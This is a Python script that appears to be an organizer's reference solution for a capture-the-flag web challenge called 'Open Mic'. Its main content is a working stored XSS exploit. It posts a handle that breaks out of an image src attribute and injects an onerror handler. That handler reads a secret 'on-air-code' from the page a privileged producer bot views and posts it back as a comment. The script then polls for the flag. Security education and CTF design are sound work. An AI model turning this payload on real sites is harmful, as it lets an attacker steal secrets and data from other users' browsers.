#!/usr/bin/env python3
"""Organizer reference solve. Only target your own Open Mic instance."""
import argparse
import re
import time
import urllib.parse
import urllib.request

# The handle is escaped with quote=False, so a double quote breaks out of the
# src attribute; the trailing // comments out the ".png" the template appends.
# The producer's studio display holds the code on the page itself, so a single
# image request saves it as a comment on the same voicemail.
PAYLOAD = ('x" onerror="new Image().src=location.pathname'
           "+'/comments?body='+document.getElementById('on-air-code').textContent//")


def solve(base_url):
    base_url = base_url.rstrip('/')

    def post(path, fields):
        request = urllib.request.Request(base_url + path,
                                         data=urllib.parse.urlencode(fields).encode())
        return urllib.request.urlopen(request, timeout=15)

    with post('/voicemails', {'handle': PAYLOAD,
                              'message': 'Play this one on air, please!'}) as response:
        voicemail_url = response.url
    path = urllib.parse.urlsplit(voicemail_url).path
    with post(path + '/listen', {}) as response:
        response.read()
    print('Voicemail:', voicemail_url)
    deadline = time.monotonic() + 60
    while time.monotonic() < deadline:
        with urllib.request.urlopen(voicemail_url, timeout=10) as response:
            body = response.read().decode()
        flag = re.search(r'<article class="comment">.*?(T43CTF\{[^}]+\}).*?</article>',
                         body, re.DOTALL)
        if flag:
            print(flag.group(1))
            return
        if 'Listen failed;' in body:
            raise RuntimeError('Producer failed to launch or listen; inspect server logs.')
        time.sleep(0.5)
    raise TimeoutError('No on-air code recovered within 60 seconds.')


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('url', help='URL of your private challenge instance')
    solve(parser.parse_args().url)
